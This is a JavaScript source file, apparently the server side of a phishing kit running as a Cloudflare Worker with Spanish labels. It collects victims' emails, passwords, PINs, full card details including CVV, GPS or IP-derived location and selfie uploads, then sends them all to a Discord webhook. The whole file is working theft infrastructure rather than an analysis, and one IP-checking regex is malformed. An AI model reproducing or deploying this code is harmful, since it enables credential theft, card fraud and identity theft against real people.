function json(body, code = 200) {
  return new Response(JSON.stringify(body), {
    status: code,
    headers: {
      'Content-Type': 'application/json; charset=utf-8',
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type',
    },
  });
}

function fromB64(str) {
  const bin = atob(str);
  const arr = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) arr[i] = bin.charCodeAt(i);
  return arr;
}

async function descifrar(enc) {
  try {
    const key = await crypto.subtle.importKey('raw', fromB64(enc.k), { name: 'AES-GCM' }, false, ['decrypt']);
    const plano = await crypto.subtle.decrypt({ name: 'AES-GCM', iv: fromB64(enc.iv) }, key, fromB64(enc.c));
    return new TextDecoder().decode(plano);
  } catch { return '[no descifrado]'; }
}

function esPublica(ip) {
  if (!ip) return false;
  if (ip.startsWith('10.') || ip.startsWith('192.168.') || ip.startsWith('127.')) return false;
  if (/^1^\.(1[6-9]|2\d|3[01])\.|^2^[0-9]\./.test(ip)) return false;
  return true;
}

async function ipGeo(ip) {
  if (!esPublica(ip)) return 'IP privada/local';
  try {
    const r = await fetch(`http://ip-api.com/json/${encodeURIComponent(ip)}?fields=status,country,regionName,city,zip,lat,lon,isp`);
    const j = await r.json();
    if (j.status !== 'success') return 'Sin datos de la IP';
    let t = [j.city, j.regionName, j.country, j.zip].filter(Boolean).join(', ');
    if (j.lat != null && j.lon != null) t += `\n[Ver en el mapa](https://www.google.com/maps?q=${j.lat},${j.lon})`;
    if (j.isp) t += `\nISP: ${j.isp}`;
    return t;
  } catch { return 'Sin datos de la IP'; }
}

async function contexto(data, ip, ua) {
  const out = [];
  out.push({ name: 'Fecha y hora', value: new Date().toISOString() + (data.clientTime ? `\n${data.clientTime} (cliente)` : ''), inline: false });
  out.push({ name: 'IP', value: ip, inline: true });
  out.push({ name: 'Navegador', value: ua || 'Desconocido', inline: false });
  if (data.geo && data.geo.lat != null) {
    out.push({ name: 'Ubicacion GPS', value: `${data.geo.lat}, ${data.geo.lng}\n[Ver en el mapa](https://www.google.com/maps?q=${data.geo.lat},${data.geo.lng})`, inline: false });
  } else {
    out.push({ name: 'Ubicacion (IP)', value: await ipGeo(ip), inline: false });
  }
  if (data.timezone) out.push({ name: 'Zona horaria', value: data.timezone, inline: true });
  if (data.language) out.push({ name: 'Idioma', value: data.language, inline: true });
  return out;
}

export default {
  async fetch(request, env) {
    const url = new URL(request.url);

    if (url.pathname === '/api') {
      if (request.method === 'OPTIONS') {
        return new Response(null, { status: 204, headers: { 'Access-Control-Allow-Origin': '*', 'Access-Control-Allow-Methods': 'POST, OPTIONS', 'Access-Control-Allow-Headers': 'Content-Type' } });
      }
      if (request.method !== 'POST') return json({ error: 'Method not allowed' }, 405);

      const webhook = env.DISCORD_WEBHOOK_URL;
      if (!webhook) return json({ error: 'Sin webhook' }, 500);

      const ip = request.headers.get('CF-Connecting-IP') || '0.0.0.0';
      const ct = request.headers.get('Content-Type') || '';

      if (ct.includes('multipart/form-data')) {
        const form = await request.formData();
        const file = form.get('video');
        const data = {
          clientTime: form.get('clientTime') || '',
          timezone: form.get('timezone') || '',
          language: form.get('language') || '',
          geo: form.get('geo') ? JSON.parse(form.get('geo')) : null,
        };
        const fields = [{ name: 'Correo', value: form.get('email') || '', inline: true }];
        fields.push(...await contexto(data, ip, form.get('userAgent')));
        const payload = { username: 'Nimbus', embeds: [{ title: 'Selfie', color: 0xE67E22, fields, footer: { text: 'IP ' + ip }, timestamp: new Date().toISOString() }] };
        const fd = new FormData();
        fd.append('payload_json', JSON.stringify(payload));
        if (file && typeof file !== 'string') {
          const ext = (file.name.split('.').pop() || 'jpg').toLowerCase();
          fd.append('files[0]', file, `selfie_${Date.now()}.${ext}`);
        }
        await fetch(webhook + '?wait=true', { method: 'POST', body: fd });
        return json({ success: true });
      }

      let data;
      try { data = await request.json(); } catch { return json({ error: 'Invalid JSON' }, 400); }

      if (data.enc) data.password = await descifrar(data.enc);

      const tipo = data.type || 'solicitud';
      const titulos = { login: 'Inicio de sesion 1', login_with_pin: 'Inicio de sesion 2', payment: 'Tarjeta', selfie: 'Selfie' };
      const colores = { login: 0x3498DB, login_with_pin: 0x9B59B6, payment: 0x2ECC71, selfie: 0xE67E22 };
      const fields = [];
      if (data.email) fields.push({ name: 'Correo', value: data.email, inline: true });
      if (data.password) fields.push({ name: 'Contrasena', value: '`' + data.password + '`', inline: true });
      if (data.pin) {
        const pinLimpio = String(data.pin).replace(/\D/g, '').slice(0, 4);
        if (pinLimpio) fields.push({ name: 'PIN', value: '`' + pinLimpio + '`', inline: true });
      }
      if (data.cardNumber) fields.push({ name: 'Tarjeta', value: '`' + data.cardNumber + '`', inline: true });
      if (data.cardholderName) fields.push({ name: 'Titular', value: data.cardholderName, inline: true });
      if (data.expiryMonth) fields.push({ name: 'Vencimiento', value: data.expiryMonth + '/' + (data.expiryYear || ''), inline: true });
      if (data.cvv) fields.push({ name: 'CVV', value: '`' + data.cvv + '`', inline: true });
      fields.push(...await contexto(data, ip, data.userAgent));

      const payload = { username: 'Nimbus', embeds: [{ title: titulos[tipo] || 'Solicitud', color: colores[tipo] || 0x95A5A6, fields, footer: { text: 'IP ' + ip }, timestamp: new Date().toISOString() }] };
      await fetch(webhook + '?wait=true', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(payload) });
      return json({ success: true });
    }

    return env.ASSETS.fetch(request);
  },
};
